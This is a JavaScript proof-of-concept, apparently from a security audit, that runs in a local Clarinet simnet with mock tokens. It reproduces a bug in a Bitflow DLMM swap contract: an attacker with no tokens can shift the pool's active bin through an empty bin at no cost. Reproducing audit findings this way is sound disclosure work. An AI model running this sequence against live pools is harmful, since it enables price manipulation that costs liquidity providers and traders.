// Direct PoC runner using @stacks/clarinet-sdk (no vitest).
// Run: node scripts/run-poc.mjs

import { initSimnet } from '@stacks/clarinet-sdk';
import { Cl } from '@stacks/transactions';

console.log('Initializing simnet...');
const simnet = await initSimnet();
const accounts = simnet.getAccounts();
const deployer = accounts.get('deployer');
const alice = accounts.get('wallet_1');
const bob = accounts.get('wallet_2');

console.log('Accounts:', { deployer, alice, bob });

// Helper: contract calls
function asAccount(account) { return account; }

function call(contract, fn, args, sender) {
  const r = simnet.callPublicFn(contract, fn, args, sender);
  return r;
}

function rov(contract, fn, args, sender = deployer) {
  return simnet.callReadOnlyFn(contract, fn, args, sender);
}

console.log('\n=== Step 1: mint tokens ===');
console.log(call('mock-sbtc-token', 'mint', [Cl.uint(100_000_000_000n), Cl.principal(deployer)], deployer).result);
console.log(call('mock-usdc-token', 'mint', [Cl.uint(500_000_000_000n), Cl.principal(deployer)], deployer).result);
console.log(call('mock-sbtc-token', 'mint', [Cl.uint(100_000_000n), Cl.principal(alice)], deployer).result);
console.log(call('mock-usdc-token', 'mint', [Cl.uint(50_000_000_000n), Cl.principal(alice)], deployer).result);

console.log('\n=== Step 2: add bin-step ===');
const factors = [];
const SCALE = 100_000_000n;
const CENTER = 500;
for (let i = 0; i < 1001; i++) {
  factors.push(Cl.uint(SCALE - BigInt(CENTER) + BigInt(i)));
}
console.log(call('dlmm-core-v-1-1', 'add-bin-step', [Cl.uint(25n), Cl.list(factors)], deployer).result);

console.log('\n=== Step 3: create pool ===');
const r = call('dlmm-core-v-1-1', 'create-pool', [
  Cl.contractPrincipal(deployer, 'dlmm-pool-sbtc-usdc-v-1-1'),
  Cl.contractPrincipal(deployer, 'mock-sbtc-token'),
  Cl.contractPrincipal(deployer, 'mock-usdc-token'),
  Cl.uint(10_000_000n),
  Cl.uint(5_000_000_000n),
  Cl.uint(1000n),
  Cl.uint(1000n), Cl.uint(3000n),
  Cl.uint(1000n), Cl.uint(3000n),
  Cl.uint(25n),
  Cl.uint(900n),
  Cl.bool(false),
  Cl.none(),
  Cl.principal(deployer),
  Cl.stringAscii('https://bitflow.finance/dlmm'),
  Cl.bool(true)
], deployer);
console.log(r.result);

// Helper: extract int/uint value from a Clarity (ok ...) response
function unwrapInt(r) {
  // Response shape: { type:'ok', value: { type:'int', value: <bigint> } }
  return r.value.value;
}
function unwrapUint(r) {
  return r.value.value;
}

console.log('\n=== Step 4: initial active-bin-id ===');
const r0 = rov('dlmm-pool-sbtc-usdc-v-1-1', 'get-active-bin-id', [], deployer).result;
const activeStart = unwrapInt(r0);
console.log('active-bin-id =', activeStart);

console.log('\n=== Step 5: walk active-bin via swap-y-for-x (4 times) ===');
for (let i = 0; i < 4; i++) {
  const curResp = rov('dlmm-pool-sbtc-usdc-v-1-1', 'get-active-bin-id', [], deployer).result;
  const curBigint = unwrapInt(curResp);
  console.log(`iter ${i} current active-bin =`, curBigint);
  const sr = call('dlmm-core-v-1-1', 'swap-y-for-x', [
    Cl.contractPrincipal(deployer, 'dlmm-pool-sbtc-usdc-v-1-1'),
    Cl.contractPrincipal(deployer, 'mock-sbtc-token'),
    Cl.contractPrincipal(deployer, 'mock-usdc-token'),
    Cl.int(curBigint),
    Cl.uint(10_000_000_000n)
  ], alice);
  if (sr.result.type === 'err') {
    console.log(`  swap FAILED:`, sr.result);
    break;
  } else {
    console.log(`  swap ok`);
  }
}

console.log('\n=== Step 6: active-bin after walk (expect 4) ===');
const r4 = rov('dlmm-pool-sbtc-usdc-v-1-1', 'get-active-bin-id', [], deployer).result;
const activeAfterWalk = unwrapInt(r4);
console.log('active-bin-id =', activeAfterWalk);

console.log('\n=== Step 7: confirm bin 4 (= unsigned 504) is empty ===');
const bin4 = rov('dlmm-pool-sbtc-usdc-v-1-1', 'get-bin-balances', [Cl.uint(504n)], deployer);
console.log('bin 4 balances =', JSON.stringify(bin4.result, null, 2));

console.log('\n=== Step 8: THE BUG — attacker (bob, no tokens) calls swap-y-for-x at empty active-bin ===');
const bobBtcBefore = unwrapUint(rov('mock-sbtc-token', 'get-balance', [Cl.principal(bob)], deployer).result);
const bobUsdcBefore = unwrapUint(rov('mock-usdc-token', 'get-balance', [Cl.principal(bob)], deployer).result);
console.log('bob balances before:', { btc: bobBtcBefore, usdc: bobUsdcBefore });

const attackResult = call('dlmm-core-v-1-1', 'swap-y-for-x', [
  Cl.contractPrincipal(deployer, 'dlmm-pool-sbtc-usdc-v-1-1'),
  Cl.contractPrincipal(deployer, 'mock-sbtc-token'),
  Cl.contractPrincipal(deployer, 'mock-usdc-token'),
  Cl.int(activeAfterWalk),
  Cl.uint(1n)
], bob);
console.log('attack result:', JSON.stringify(attackResult.result, null, 2));

const bobBtcAfter = unwrapUint(rov('mock-sbtc-token', 'get-balance', [Cl.principal(bob)], deployer).result);
const bobUsdcAfter = unwrapUint(rov('mock-usdc-token', 'get-balance', [Cl.principal(bob)], deployer).result);
console.log('bob balances after:', { btc: bobBtcAfter, usdc: bobUsdcAfter });

const r5 = rov('dlmm-pool-sbtc-usdc-v-1-1', 'get-active-bin-id', [], deployer).result;
const activeAfterAttack = unwrapInt(r5);
console.log('active-bin-id AFTER attack =', activeAfterAttack);
console.log(`(expected: ${activeAfterWalk + 1n} if the bug fires, ${activeAfterWalk} if patched)`);

console.log('\n=== VERDICT ===');
const balancesUnchanged = bobBtcBefore === bobBtcAfter && bobUsdcBefore === bobUsdcAfter;
const activeBinShifted = activeAfterAttack === activeAfterWalk + 1n;
console.log('Bob balances unchanged:', balancesUnchanged);
console.log('Active-bin shifted by +1:', activeBinShifted);
if (balancesUnchanged && activeBinShifted) {
  console.log('\n>>> H-BF1 BUG CONFIRMED: free active-bin walk through empty bin at zero token cost <<<');
} else {
  console.log('\n>>> Bug NOT reproduced — investigate <<<');
}
